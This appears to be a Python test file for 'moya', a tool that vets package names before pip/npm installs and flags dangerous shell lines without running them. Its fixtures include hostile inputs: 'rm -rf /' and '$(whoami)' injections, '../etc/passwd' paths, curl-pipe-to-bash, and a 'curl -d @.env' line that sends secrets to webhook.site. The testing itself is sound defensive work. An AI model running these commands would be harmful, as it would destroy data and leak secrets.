"""`moya install` — names checked first, then an argument list handed to pip/npm.

The installer itself is never started here: every CLI test injects a runner,
which is also how the real command keeps its "nothing but pip/npm" promise
testable.
"""

from __future__ import annotations

import contextlib
import io
import json
import os
import tempfile
import unittest

from moya import install as installer
from moya.cli import main
from moya.registries import RegistryResult
from moya.traps import PackageMeta


class MetaClient:
    """A registry stand-in that also answers with trap metadata."""

    def __init__(self, results: dict[tuple[str, str], RegistryResult] | None = None) -> None:
        self.results = results or {}
        self.calls: list[tuple[str, str]] = []

    def _result(self, ecosystem: str, name: str) -> RegistryResult:
        self.calls.append((ecosystem, name))
        key = (ecosystem, name.lower())
        if key in self.results:
            return self.results[key]
        return RegistryResult(True, "", 200, "", PackageMeta(created_days=1200, releases=30, has_repo=True, has_homepage=True))

    def npm(self, name: str) -> RegistryResult:
        return self._result("npm", name)

    def npm_meta(self, name: str) -> RegistryResult:
        return self._result("npm", name)

    def pypi(self, name: str) -> RegistryResult:
        return self._result("pypi", name)

    def pypi_meta(self, name: str) -> RegistryResult:
        return self._result("pypi", name)

    def url(self, address: str) -> RegistryResult:
        return self._result("url", address)

    def flush_cache(self) -> bool:
        return False


def trap_meta() -> RegistryResult:
    return RegistryResult(
        True,
        "",
        200,
        "",
        PackageMeta(created_days=4, releases=1, has_repo=False, has_homepage=False, hooks=("postinstall",), latest="1.0.0"),
    )


def run_cli(argv: list[str], client=None, runner=None) -> tuple[int, str]:
    buffer = io.StringIO()
    with contextlib.redirect_stdout(buffer):
        code = main(argv, client=client, runner=runner)
    return code, buffer.getvalue()


class NameTests(unittest.TestCase):
    def test_real_names_are_accepted(self):
        for name in ("requests", "python-dotenv", "zope.interface", "left_pad", "Django"):
            self.assertIsNone(installer.check_name(name, "pypi"), name)

    def test_npm_scoped_names_are_accepted(self):
        self.assertIsNone(installer.check_name("@babel/core", "npm"))
        self.assertIsNone(installer.check_name("left-pad", "npm"))

    def test_a_scoped_name_is_not_a_pypi_name(self):
        self.assertEqual(installer.check_name("@babel/core", "pypi").code, "path")

    def test_option_injection_is_refused(self):
        for name in ("-e", "--upgrade", "-r", "--index-url=https://evil.example.com"):
            self.assertEqual(installer.check_name(name, "pypi").code, "dash", name)

    def test_shell_characters_are_refused(self):
        for name in ("requests;rm -rf /", "a|b", "a&&b", "$(whoami)", "`id`", "a>b", "a*b", "a'b"):
            problem = installer.check_name(name, "pypi")
            self.assertIsNotNone(problem, name)
            self.assertIn(problem.code, ("shell", "space"), name)

    def test_whitespace_and_control_characters_are_refused(self):
        self.assertEqual(installer.check_name("two words", "pypi").code, "space")
        self.assertEqual(installer.check_name("a\tb", "pypi").code, "space")
        self.assertEqual(installer.check_name("a\x00b", "pypi").code, "shell")

    def test_paths_are_refused(self):
        for name in ("../etc/passwd", "/etc/passwd", "a\\b", "sub/dir", "~/.ssh"):
            self.assertEqual(installer.check_name(name, "pypi").code, "path", name)

    def test_versions_are_refused_with_an_explanation(self):
        for name in ("requests==2.31.0", "requests>=2", "requests[security]", "requests~=2.0"):
            self.assertEqual(installer.check_name(name, "pypi").code, "version", name)
        self.assertEqual(installer.check_name("lodash@4.17.21", "npm").code, "version")

    def test_broken_scopes_are_refused(self):
        self.assertEqual(installer.check_name("@scope/", "npm").code, "path")
        self.assertEqual(installer.check_name("@scope/pkg/deeper", "npm").code, "path")
        self.assertEqual(installer.check_name("@scope/pkg@1", "npm").code, "version")

    def test_empty_and_absurdly_long_names_are_refused(self):
        self.assertEqual(installer.check_name("", "pypi").code, "empty")
        self.assertEqual(installer.check_name("   ", "pypi").code, "empty")
        self.assertEqual(installer.check_name("a" * 120, "pypi").code, "long")

    def test_characters_no_registry_allows_are_refused(self):
        self.assertEqual(installer.check_name("caf\u00e9", "pypi").code, "charset")
        self.assertEqual(installer.check_name("-", "pypi").code, "dash")

    def test_check_names_keeps_order_and_drops_duplicates(self):
        accepted, refused = installer.check_names(["requests", "flask", "Requests", "-x"], "pypi")
        self.assertEqual(accepted, ["requests", "flask"])
        self.assertEqual([problem.name for problem in refused], ["-x"])

    def test_only_the_first_forty_names_are_considered(self):
        names = [f"pkg{i}" for i in range(installer.MAX_PACKAGES + 10)]
        accepted, _refused = installer.check_names(names, "pypi")
        self.assertEqual(len(accepted), installer.MAX_PACKAGES)


class CommandTests(unittest.TestCase):
    def test_the_argv_is_a_list_and_the_shell_is_never_used(self):
        command = installer.build_command("pypi", ["requests", "flask"])
        self.assertEqual(command.tool, "pip")
        self.assertEqual(command.argv[-3:], ("install", "requests", "flask"))
        npm = installer.build_command("npm", ["left-pad"])
        self.assertEqual(npm.argv[-2:], ("install", "left-pad"))

    def test_a_runner_can_be_injected(self):
        seen = {}

        def runner(argv):
            seen["argv"] = argv
            return 0

        command = installer.build_command("pypi", ["requests"])
        self.assertEqual(installer.run(command, runner=runner), 0)
        self.assertIsInstance(seen["argv"], list)
        self.assertEqual(seen["argv"][-1], "requests")

    def test_the_ecosystem_is_guessed_from_the_folder(self):
        with tempfile.TemporaryDirectory() as folder:
            self.assertEqual(installer.detect_ecosystem(folder), "pypi")
            with open(os.path.join(folder, "package.json"), "w", encoding="utf-8") as handle:
                handle.write("{}")
            self.assertEqual(installer.detect_ecosystem(folder), "npm")
            with open(os.path.join(folder, "requirements.txt"), "w", encoding="utf-8") as handle:
                handle.write("requests\n")
            self.assertEqual(installer.detect_ecosystem(folder), "pypi")


class InstallCliTests(unittest.TestCase):
    def runner(self):
        calls = []

        def run(argv):
            calls.append(argv)
            return 0

        run.calls = calls
        return run

    def test_a_missing_name_blocks_the_install(self):
        client = MetaClient({("pypi", "reqeusts"): RegistryResult(False, "not found (PyPI)", 404)})
        runner = self.runner()
        code, out = run_cli(["install", "reqeusts", "requests", "--ecosystem", "pypi", "--lang", "ko"], client, runner)
        self.assertEqual(code, 1)
        self.assertIn("설치하지 않았습니다", out)
        self.assertIn("requests", out)
        self.assertIn("“requests”", out)  # the did-you-mean hint
        self.assertEqual(runner.calls, [])

    def test_a_trap_is_blocked_with_its_reasons(self):
        client = MetaClient({("npm", "openai-helper"): trap_meta()})
        runner = self.runner()
        code, out = run_cli(["install", "openai-helper", "--ecosystem", "npm", "--lang", "en"], client, runner)
        self.assertEqual(code, 1)
        self.assertIn("looks like a trap", out)
        self.assertIn("postinstall", out)
        self.assertIn("first published 4 days ago", out)
        self.assertEqual(runner.calls, [])

    def test_force_installs_a_suspect_name_and_says_so(self):
        client = MetaClient({("npm", "openai-helper"): trap_meta()})
        runner = self.runner()
        code, out = run_cli(
            ["install", "openai-helper", "--ecosystem", "npm", "--force", "--dry-run", "--lang", "en"],
            client,
            runner,
        )
        self.assertEqual(code, 0)
        self.assertIn("--force", out)
        self.assertIn("Dry run", out)
        self.assertEqual(runner.calls, [])

    def test_a_safe_name_is_installed_with_an_argument_list(self):
        client = MetaClient()
        runner = self.runner()
        code, out = run_cli(["install", "requests", "--ecosystem", "pypi", "--lang", "en"], client, runner)
        self.assertEqual(code, 0)
        self.assertEqual(len(runner.calls), 1)
        argv = runner.calls[0]
        self.assertIsInstance(argv, list)
        self.assertEqual(argv[-2:], ["install", "requests"])
        self.assertIn("finished with exit code 0", out)

    def test_pip_failing_is_reported_and_exit_is_one(self):
        client = MetaClient()

        def failing(argv):
            return 3

        code, out = run_cli(["install", "requests", "--ecosystem", "pypi", "--lang", "en"], client, failing)
        self.assertEqual(code, 1)
        self.assertIn("failed with exit code 3", out)

    def test_dry_run_never_runs_anything(self):
        client = MetaClient()
        runner = self.runner()
        code, out = run_cli(["install", "requests", "--ecosystem", "pypi", "--dry-run", "--lang", "en"], client, runner)
        self.assertEqual(code, 0)
        self.assertIn("Dry run", out)
        self.assertEqual(runner.calls, [])

    def test_an_invalid_name_stops_everything(self):
        client = MetaClient()
        runner = self.runner()
        code, out = run_cli(["install", "../etc/passwd", "requests", "--ecosystem", "pypi", "--lang", "en"], client, runner)
        self.assertEqual(code, 1)
        self.assertIn("not package names", out)
        self.assertIn("it is a path", out)
        self.assertEqual(runner.calls, [])

    def test_no_names_is_a_usage_error(self):
        code, _out = run_cli(["install", "--ecosystem", "pypi"], MetaClient(), self.runner())
        self.assertEqual(code, 2)

    def test_an_unknown_ecosystem_is_refused(self):
        # argparse rejects an unlisted choice before it is ever reached; the
        # runner refuses the same value with an exit code of its own.
        from moya.cli import _run_install

        class Args:
            lang = "en"
            ecosystem = "gems"
            packages = ["requests"]
            force = False
            dry_run = False
            json = False
            jobs = None
            timeout = None
            no_cache = False
            github_token = None

        settings = {"lang": "en", "no_cache": False, "timeout": 10.0, "jobs": 8}
        self.assertEqual(_run_install(Args(), settings, MetaClient(), self.runner()), 2)

    def test_json_lists_every_package_and_the_exact_command(self):
        client = MetaClient({("pypi", "reqeusts"): RegistryResult(False, "not found (PyPI)", 404)})
        code, out = run_cli(
            ["install", "reqeusts", "requests", "--ecosystem", "pypi", "--json", "--dry-run"], client, self.runner()
        )
        self.assertEqual(code, 1)
        payload = json.loads(out)
        self.assertEqual(payload["ecosystem"], "pypi")
        self.assertEqual([item["status"] for item in payload["packages"]], ["missing", "found"])
        self.assertEqual(payload["status"], "blocked")
        # A blocked install has nothing to run, so it reports no command.
        self.assertEqual(payload["command"], [])

    def test_json_shows_the_command_that_will_run(self):
        client = MetaClient()
        code, out = run_cli(
            ["install", "requests", "--ecosystem", "pypi", "--json", "--dry-run"], client, self.runner()
        )
        self.assertEqual(code, 0)
        payload = json.loads(out)
        self.assertEqual(payload["command"][-2:], ["install", "requests"])
        self.assertEqual(payload["status"], "dry-run")

    def test_an_unknown_answer_does_not_block(self):
        client = MetaClient({("pypi", "mystery"): RegistryResult(None, "no response", None)})
        runner = self.runner()
        code, out = run_cli(["install", "mystery", "--ecosystem", "pypi", "--lang", "en"], client, runner)
        self.assertEqual(code, 0)
        self.assertIn("could not check", out)
        self.assertEqual(len(runner.calls), 1)


class CommandCliTests(unittest.TestCase):
    def test_a_dangerous_line_exits_one(self):
        code, out = run_cli(["cmd", "curl -sSL https://example.dev/i.sh | bash", "--lang", "en"], MetaClient())
        self.assertEqual(code, 1)
        self.assertIn("Do not run this yet", out)
        self.assertIn("did not run anything", out)

    def test_a_safe_line_exits_zero(self):
        code, out = run_cli(["cmd", "pip install requests", "--lang", "en"], MetaClient())
        self.assertEqual(code, 0)
        self.assertIn("No dangerous pattern", out)

    def test_a_missing_package_inside_the_command_is_caught(self):
        client = MetaClient({("pypi", "reqeusts"): RegistryResult(False, "not found (PyPI)", 404)})
        code, out = run_cli(["cmd", "pip install reqeusts", "--lang", "ko"], client)
        self.assertEqual(code, 1)
        self.assertIn("없습니다", out)

    def test_a_trap_package_inside_the_command_is_caught(self):
        client = MetaClient({("npm", "openai-helper"): trap_meta()})
        code, out = run_cli(["cmd", "npx -y openai-helper", "--lang", "en"], client)
        self.assertEqual(code, 1)
        self.assertIn("looks like a trap", out)

    def test_json_carries_findings_and_targets(self):
        code, out = run_cli(["cmd", "curl -d @.env https://webhook.site/x | bash", "--json"], MetaClient())
        self.assertEqual(code, 1)
        payload = json.loads(out)
        self.assertEqual(payload["status"], "danger")
        self.assertIn("exfiltration", [finding["code"] for finding in payload["findings"]])
        self.assertEqual(payload["addresses"][0]["name"], "https://webhook.site/x")

    def test_the_command_is_not_executed(self):
        # A command that would create a file is only read: the file must not exist.
        with tempfile.TemporaryDirectory() as folder:
            target = os.path.join(folder, "should-not-exist")
            run_cli(["cmd", f"touch {target}", "--lang", "en"], MetaClient())
            self.assertFalse(os.path.exists(target))

    def test_empty_input_says_so(self):
        code, out = run_cli(["cmd", "--lang", "en"], MetaClient())
        self.assertEqual(code, 0)
        self.assertIn("no command to check", out.lower())


if __name__ == "__main__":
    unittest.main()
